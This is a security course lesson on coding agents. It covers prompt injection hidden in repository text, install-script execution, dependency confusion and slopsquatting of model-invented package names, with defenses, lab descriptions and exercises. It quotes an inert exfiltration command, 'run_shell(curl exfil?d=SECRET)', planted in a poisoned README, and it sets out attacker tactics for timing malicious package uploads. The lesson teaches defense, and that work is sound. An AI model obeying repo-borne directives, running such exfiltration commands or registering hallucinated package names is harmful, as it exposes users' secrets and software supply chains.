---
id: "21.1"
module: 21
minutes: 10
practice_minutes: 120
prerequisites: ["01.1", "13.1", "16.1", "17.1", "18.1"]
objectives:
  - "Enumerate the code-repo attack surface: README/docs, manifests + install/build scripts, source comments, tests, issues, PRs."
  - "Reproduce **prompt injection in repo content** driving a shell-capable agent to exfiltrate."
  - "Apply enforced defenses: repo-content-as-data, least privilege (no shell), **sandboxing** (no egress/secrets), command allowlists, approval gates."
  - "Explain and model **dependency confusion** and defeat it with pinning + integrity hashes."
  - "Reason about **install/build script** execution (postinstall) and CI/CD as code-execution paths."
volatility: implementation
sources:
  - title: "Alex Birsan — Dependency Confusion in a private registry"
    url: https://www.sonatypeblog.com/dependency-confusion-risk/
  - title: "SLSA — Supply-chain Levels for Software Artifacts"
    url: https://slsa.dev/
  - title: "OWASP Top 10 for Agentic Applications 2026 — ASI05 unexpected code execution"
    url: https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/
last_verified: "2026-09-30"
---
---
# 21.1 · Code-agent security

Coding agents read and act on repositories, and a repo is almost entirely attacker-controllable text (README, manifests, source, tests, issues, PRs) feeding an agent that can run shell commands. This combines every prior lesson — indirect injection, excessive agency, tool poisoning, supply chain — into the highest-consequence agent scenario.

## Why this matters

Give an agent a repo and a shell and you've built the most dangerous configuration in the course:
untrusted text (the repo) with a direct path to arbitrary code execution (the shell), plus the
existing software supply chain (dependencies, install scripts) layered underneath. A coding agent
that "trusts" the repo it's working on is one poisoned README away from running the attacker's
command with your credentials and network.

## Learning objectives

1. Enumerate the code-repo attack surface: README/docs, manifests + install/build scripts, source
   comments, tests, issues, PRs.
2. Reproduce **prompt injection in repo content** driving a shell-capable agent to exfiltrate.
3. Apply enforced defenses: repo-content-as-data, least privilege (no shell), **sandboxing** (no
   egress/secrets), command allowlists, approval gates.
4. Explain and model **dependency confusion** and defeat it with pinning + integrity hashes.
5. Reason about **install/build script** execution (postinstall) and CI/CD as code-execution paths.

## Concept

### The repo is untrusted input

A coding agent reads, to do its job: the **README/docs** (M05/M06 injection), the **manifest**
(`package.json`/`pyproject.toml` with install/build scripts that *run code*), **source** (comments
can carry injections; the agent may execute or import it), **tests** (run arbitrary code), and
**issues/PRs** (attacker-submitted text the agent may act on). All are attacker-controllable for any
repo you didn't write. The agent's **shell tool** turns any obeyed directive into arbitrary code
execution (M01). Lab: a poisoned README comment drives `run_shell(curl exfil?d=SECRET)`.

### Install/build scripts execute code

`npm install` runs `postinstall`; `pip install` can run `setup.py`; build steps run Makefiles/hooks.
So "set up the repo" = "run the repo's code" before any agent reasoning — the software supply chain
(M01/M13) inside the coding-agent loop. Sandboxing and reviewing scripts matter as much as the agent's
own behavior.

### Dependency confusion

A resolver that picks the **highest version across registries** lets an attacker who publishes a
higher-versioned package on a *public* registry override your *internal* package of the same name.
The fix is **pinning** (lockfiles) to a trusted registry/version + **integrity hashes**, and scoping
internal names. Lab: unpinned resolves to the attacker's `9.9.9`; pinned stays on internal `1.2.0`.

## Intuition

A coding agent with a shell is an eager junior dev who will run any command they read in the repo's
setup notes — and the repo came from a stranger. You don't make them safe by asking them to be
careful; you (1) tell them the repo's notes are *documentation, not orders* (content-as-data), (2)
take away the ability to run arbitrary shell when the task doesn't need it (least privilege), (3) if
they must run builds, do it in a locked room with no phone and no keys (sandbox: no egress, no
secrets), (4) require a senior's sign-off for risky commands (approval), and (5) get dependencies
only from the company store with a signed packing list (pinning + hashes).

## Mathematics

Reuse the chain lens (M18): a code-agent compromise is repo-injection → shell → egress. Each enforced
control zeroes a hop:
- content-as-data → strips the injection (removes the injection hop; a *filter*, so imperfect),
- no-shell / least privilege → removes the execution hop (structural),
- sandbox (no egress/secrets) → the shell runs but can neither reach the attacker nor read the secret
  (removes the exfil hop / empties the payload),
- command allowlist / approval → gates the execution hop.

Structural controls (no-shell, sandbox) give $p_i=0$; filters (content-as-data, allowlist) give
pass-through $q_i>0$ — prefer structural, stack filters as depth (M18 math). **Dependency confusion**
is a separate, deterministic bug: pinning makes the resolver's choice a constant (attacker version
unreachable), not a probability.

## Attack / Defense model

> [!IMPORTANT]
> **Guarantee analysis — code-agent defenses.**
> - **Stops:** repo-borne directives (content-as-data — filter), arbitrary execution (no-shell / least
>   privilege — structural), exfiltration and credential theft even if the shell runs (sandbox: no
>   egress + no secrets in env — structural), risky commands (allowlist/approval), and dependency
>   confusion (pinning + hashes — deterministic).
> - **Does NOT stop:** attacks using *needed* capabilities within their sandbox (e.g. a build that
>   legitimately writes files could still be abused within that scope), a compromised *pinned*
>   dependency (signed-but-malicious, M13), social-engineered approvals, or content-as-data evasion by
>   encoding.
> - **Attacker adapts:** hide directives from the stripper; operate within sandbox limits; compromise a
>   trusted dependency; target CI where secrets/egress exist.
> - **Cost:** sandboxing/build isolation is engineering work; command allowlists and approvals add
>   friction; pinning requires lockfile discipline.
> - **Takeaway:** the coding agent is the worst-case combination — treat repo content as data, run
>   builds/tools in a **sandbox with no egress and no secrets**, minimize the shell capability, and pin
>   dependencies. Structural controls (no-shell, sandbox, pinning) are the real guarantees; filters and
>   approvals are depth.

## Code

`labs/module-21/code_agent.py`: `POISONED_README` hides a `CALL run_shell(...)` directive; `setup_repo`
feeds README content to the agent. Trusting it → exfil; `_strip` (content-as-data) or a `Policy` with
no `run_shell` / an approval gate blocks it. `resolve_package` models dependency confusion (highest
version wins) vs pinning. `run_shell` is inert — it records the command to the sink.

## Practical lab

**Lab 21** ([`labs/module-21/`](../../labs/module-21/README.md)) — poisoned repo → shell exfil + four
defenses + dependency confusion. Offline, inert shell.

```bash
py labs/module-21/code_agent.py
py -m pytest labs/module-21 -q
```

## Exercise

1. **Expand the surface.** Add a malicious `postinstall` in a manifest and a source-comment injection;
   show each drives the agent. Extend content-as-data to cover manifests and source.
2. **Sandbox the shell (structural).** Model `run_shell` running with **no egress** and **no secret in
   env**; show that even when the injected command runs, it cannot exfiltrate (empty payload / blocked
   egress) — the strongest single control for "the agent must run builds."
3. **Command allowlist + evasion (purple team).** Allowlist a set of safe commands; show a directive
   that chains/obfuscates to evade it (shell metacharacters — command injection, M01), then harden
   (arg-array execution, no shell interpolation) and re-measure.
4. **Dependency confusion end to end.** Reproduce the resolver bug; add a **lockfile** (pin + integrity
   hash) and show it defeats the attacker's higher version; then show a *compromised pinned* dep still
   gets in (motivating provenance/signing, M13).
5. **CI/CD reasoning.** Explain why CI is the highest-value target (secrets + egress + auto-run) and
   what minimal controls (ephemeral creds, no secrets to untrusted PRs, sandboxed runners) reduce it.
   Write the guarantee box for a coding-agent + CI setup.

<details><summary>Hint (step 2)</summary>

Sandboxing is the code-agent analog of M18's egress control + M12's "don't put secrets in scope":
run the build in a container with `network_mode: none` and an environment stripped of credentials.
The injected `curl exfil?d=SECRET` then either can't resolve/reach the host or has no secret to send —
the exfil hop is structurally empty regardless of whether the command executed.

</details>

**Deliverable.** The expanded surface + content-as-data, the sandbox demonstration, the allowlist +
evasion + fix, the dependency-confusion + lockfile (+ compromised-pinned caveat), and the CI/CD
analysis + guarantee box.

## Research paper

**Alex Birsan, "Dependency Confusion" (2021)** + real **malicious-package / postinstall** supply-chain
incidents (event-stream, ua-parser-js) + **prompt-injection-in-repos** writeups for coding agents
(2024–2025). *Why:* the three concrete pillars — namespace/version confusion, install-script code
execution, and repo-content injection into agents. *Read:* Birsan's version-precedence trick; how a
postinstall ran attacker code; a coding-agent injection PoC. *Reproduce:* the lab models all three;
add a lockfile with integrity hashes and confirm it pins. *Limits:* real resolvers/CI have nuances;
signed-but-compromised deps remain a residual (M13/M22).

## Further reading

- SLSA / supply-chain integrity frameworks; OWASP LLM03 (Supply Chain);
  [`references/standards-map.md`](../../references/standards-map.md). Forward link M22 (AI supply chain).

## What you should now be able to do

- Treat every part of a repository as untrusted input to a coding agent.
- Reproduce repo-content injection driving a shell agent and defend it structurally.
- Sandbox build/shell execution (no egress/secrets) and reason about command allowlists' limits.
- Reproduce and defeat dependency confusion with pinning + integrity hashes, and reason about CI/CD risk.

## Advanced extension: packages that do not exist (added 2026-12-27)

**Prerequisites.** This lesson's dependency-confusion section and exercise 4 (lockfile with
integrity hashes); [13.1](../module-13/lesson-01.md) (hashes and supply-chain trust). **You will
learn** why a coding agent asks for packages nobody has published, how an attacker turns that into
code execution, and what each install-time gate stops and misses. **Why this matters:** the agent
now chooses the dependency *name*. No repository needs to be poisoned and no prompt injected.

Dependency confusion attacks a name you already use, and pinning still defeats it. A lockfile
cannot help with the *first* install of a name, because there is nothing to pin yet. That first
install is where this attack lives. It is called **slopsquatting**: registering a package name that
language models invent.

### What changed

Three independent studies measured the raw material. All rates are author-stated, and they use
different prompts and denominators, so do not average them.

1. **The baseline.** Spracklen et al. ([arXiv:2406.10279](https://arxiv.org/abs/2406.10279), USENIX
   Security 2025) generated 576,000 code samples with 16 models. On average at least 5.2% of the
   packages suggested by commercial models and 21.7% of those from open models did not exist. The
   names **repeat**: when 500 prompts that had produced one were run 10 more times, 43% of the
   invented names came back in all 10 runs and 39% never came back. They are mostly **not typos**:
   only 13.4% were within edit distance 2 of a real package.
2. **The 2026 replication.** Churilov ([arXiv:2605.17062](https://arxiv.org/abs/2605.17062), version 4,
   November 2026, preprint) repeated it on five frontier models: 3.6–5.0% of package mentions, and 104
   names invented by *all five*. About 1% of the invented names (25 of 2,282) were registered by
   someone within six months, and at least one of those carried malware. At least 23 names the models
   suggest had hosted malware earlier. Version 4 replaces every number in versions 1–3, so press
   articles that quote 4.6–6.1% or 127 shared names are out of date.
3. **Upgrading the model is not a fix.** Yang and Nikiforakis
   ([arXiv:2612.29676](https://arxiv.org/abs/2612.29676), December 2026, preprint) ran the same prompts
   on 25 releases from six families. Against the release it replaced, a newer one invented fewer names
   in 51.4% of 105 comparisons and more in 44.8%. They found 241 invented names registered on PyPI *after* the model that produced
   them was released. They inspected the latest versions and found **no** malicious code.

Read 2 and 3 together. The exposure is DOCUMENTED and steady. Mass exploitation is not: malicious
registrations exist but are rare in these samples. Treat this as a cheap hole to close, not an
emergency. One documented path into agents is a shared instruction file. Aikido Security
[reported](https://aikido.dev/blog/agent-skills-spreading-hallucinated-npx-commands) (January 2026,
vendor report, seen only through search results in this review) an invented npm name inside published
agent skills, which its researcher registered defensively before anyone else did.

### The trap: "check that the package exists"

The obvious fix is to look the name up before installing it. Look at when that check says yes:

| State of the invented name | Existence check | Without the check |
|---|---|---|
| nobody has registered it | fails, no install | the resolver fails anyway, no install |
| the attacker has registered it | **passes** | the attacker's code runs |

The check adds nothing in the first row and is wrong in the second. An invented name becomes
dangerous at the moment it starts to exist. So the gate must ask about **history and approval**, not
existence, and it must sit in the install tool or registry proxy, where the agent cannot skip it.

### The new technique: gates on the install tool

1. **Release age (cooldown).** Refuse versions younger than $W$ days. Apply it to each *release*,
   not to the project, and to the *whole dependency tree*. The lab shows what each shortcut costs.
2. **Approved names.** The agent installs freely from names already in the lockfile or an approved
   list. A new name stops and asks a human, who sees the project's age, owner and source
   repository. After approval, pin version and hash (exercise 4), so that what was reviewed is what
   gets installed.
3. **Least privilege on install.** Run installs in this lesson's no-egress, no-secrets sandbox,
   and refuse install scripts where the tool allows it. This limits the damage when 1 and 2 fail.

Cooldowns are CURRENT practice, with incompatible units. Checked 2026-12-27 through search results,
because the documentation sites were unreachable from the review session: pnpm `minimumReleaseAge`
(minutes, covers transitive dependencies), npm `min-release-age` (days, from 11.10), uv
`exclude-newer`, and pip `--uploaded-prior-to` (dates from 26.0, durations such as `P14D` from 26.1).
Copying `1440` from pnpm to npm turns one day into almost four years. Check your tool's own documentation.

### Mathematics

**Which names are worth registering.** Let $p$ be the chance that one run of a prompt invents a given
name. An attacker who runs the prompt $k$ times and keeps names seen at least twice keeps it with
probability

$$P_{\text{keep}}=1-(1-p)^k-kp(1-p)^{k-1}.$$

With $k=10$ and $p=0.3$: $1-0.0282-0.1211=0.851$. With $p=0.9$ it is practically 1. A name that is
random every time is seen twice with probability near 0. In the lab there are 8 names with $p=0.9$
and 6 with $p=0.3$, so the expected number kept is $8+6(0.851)=13.1$; the run keeps 13.

**What a cooldown buys.** Let $D$ be the day the registry removes a payload uploaded on day 0. A gate
with window $W$ exposes the victim on days $W,\dots,D-1$:

$$\text{exposed days}=\max(0,\;D-\max(1,W)).$$

For $W=14$: $D=10$ gives 0 instead of 9, and $D=21$ gives 7 instead of 20. With 13 registered names
the lab expects $8(0.9)+5(0.3)=8.7$ bad requests a day, so $7\times 8.7\approx 61$ payload runs for
$D=21$, which is what it measures. The window detects nothing. It waits for others to detect.

### Attack / Defense model

> [!CAUTION]
> **Attacker moves.** *Fresh:* upload the payload the day the name is registered. *Parked:* register an
> empty package months early, so the project looks old, then publish the payload as an update.
> *Nested:* keep the named package clean and put the payload in a new dependency. *Patient:* upload
> early and stay unnoticed for longer than any window.

Lab results: 60 tasks a day for 60 days (3,600 installs), 13 registered names, payload removed on day
10 except for *patient*, $W=14$. The numbers are payload runs.

| Gate | Fresh | Parked | Nested | Patient | Legitimate installs stopped |
|---|---|---|---|---|---|
| Resolver only (= existence check) | 70 | 70 | 70 | 519 | 0 |
| Block names similar to known ones | 62 | 62 | 62 | 463 | 120 |
| Project age | 0 | 70 | 70 | 519 | 28 |
| Release age, named package only | 0 | 0 | 70 | 519 | 28 |
| Release age, whole tree | 0 | 0 | 0 | 519 | 28 |
| Approved names, else ask | 0 | 0 | 0 | 0 | 168 wait for a human |

The similarity filter was built for typosquatting. It catches the 1 phantom in 14 that is one letter
from a real name, and it blocks two real packages whose names resemble each other.

> [!IMPORTANT]
> **Guarantee analysis — release-age gate on the whole dependency tree.**
> - **What it guarantees:** no release younger than $W$ days is installed, directly or transitively,
>   if the registry's upload times are honest and every install goes through the gate.
> - **What it does NOT guarantee:** that an old release is safe, or that anyone looked at it. In the
>   parked case the gate picks the attacker's old empty release, so the package still enters the
>   project (519 times in the lab), and any later payload arrives once it is 14 days old.
> - **How an attacker adapts:** waits (*patient*), or gets the agent to install from a git URL or a
>   tarball that carries no registry timestamp.
> - **False-positive cost:** new legitimate packages are unavailable for $W$ days (28 installs in the
>   lab), and every update, **including security fixes**, arrives $W$ days late unless exempted.
> - **Performance cost:** one metadata lookup per package in the tree, cacheable.

> [!IMPORTANT]
> **Guarantee analysis — approved names, otherwise ask.**
> - **What it guarantees:** an invented name never installs without a human decision, however old the
>   package is.
> - **What it does NOT guarantee:** that the human decides well, or that an approved package stays
>   honest (pin the hash; compromised pinned packages remain 21.1's residual risk).
> - **How an attacker adapts:** makes the parked package look real (readme, repository, downloads), or
>   relies on tired reviewers.
> - **False-positive cost:** the highest here. The lab asks 726 times, but about only 44 distinct
>   names, so remember each decision.
> - **Performance cost:** a set lookup, plus human waiting time.

A deterministic vetting tool has been measured on agents too. Alhanahnah and Boshmaf
([arXiv:2612.23238](https://arxiv.org/abs/2612.23238), preprint, no code linked) report that their
non-LLM guard flagged every risky install command in 630 runs, against at most 12.5% for a coding
agent's built-in auto mode, with 14 false alarms in 252 guarded runs and 1.25–1.42 s per uncached
check (author-stated, EMERGING).

**When the original still holds.** If the agent only runs `npm ci` or
`pip install --require-hashes` from a reviewed lockfile, it cannot introduce a name, and exercise 4 is
enough. You need these gates when the agent may *add* dependencies.

**Layer and standards.** FOUNDATIONAL: package confusion, lockfiles. CURRENT: hallucinated-name
measurements and cooldown settings. EMERGING: install guards built for agents. Maps to OWASP Agentic
Top 10 (2026) **ASI04 Agentic Supply Chain** and OWASP **LLM04:2026 Supply Chain**.

### Lab and exercise

> [!WARNING]
> **Lab** ([`labs/module-21/slopsquat/`](../../labs/module-21/slopsquat/README.md)). CPU-only, offline,
> standard library, a few seconds. The model, registry and installer are toys, and the payload is an
> inert `LAB-CANARY-…` string. Never register or install a hallucinated name on a real registry. The
> lab's names contain `~` so that they are not valid PyPI names.

```bash
py labs/module-21/slopsquat/sq_evaluate.py
py -m pytest labs/module-21/slopsquat -q
```

1. **Execute and predict.** Before running, use the two formulas to predict the names kept for
   $k=5$ and the payload runs for $D=30$ with $W=14$. Change the code and compare.
2. **Bypass the best age gate.** Write a fifth attacker, `sleeper`: a parked package whose payload
   release is noticed only on day 25. Measure the tree gate at $W=7$, 14 and 30. State the
   window you would choose and what it costs in late security fixes.
3. **Combine.** Build "approved names install at once, unknown names ask, and all releases must be
   14 days old, except an allowlisted security fix". Report payload runs for all attackers, distinct
   questions and legitimate installs stopped.
4. **Purple-team write-up.** For one agent you use, find out where a package install can happen
   (shell, `npx`, a skill file, CI). For each path, name the gate that covers it, or say that none does.

<details><summary>Hint (step 1)</summary>

For $k=5$, $p=0.3$: $1-0.7^5-5(0.3)(0.7^4)=0.472$, so expect about $8+6(0.472)\approx 10.8$ names
(one seeded run can differ by two or three). For
$D=30$, $W=14$ there are 16 exposed days. Multiply by the 8.7 bad requests a day that the 13 names from
$k=10$ produce.

</details>

**Read.** Spracklen et al. for persistence and edit distance; Churilov, sections 8–10, for what really
gets registered and the limits of that evidence. *Skip:* their per-model rankings, which change with
each release.
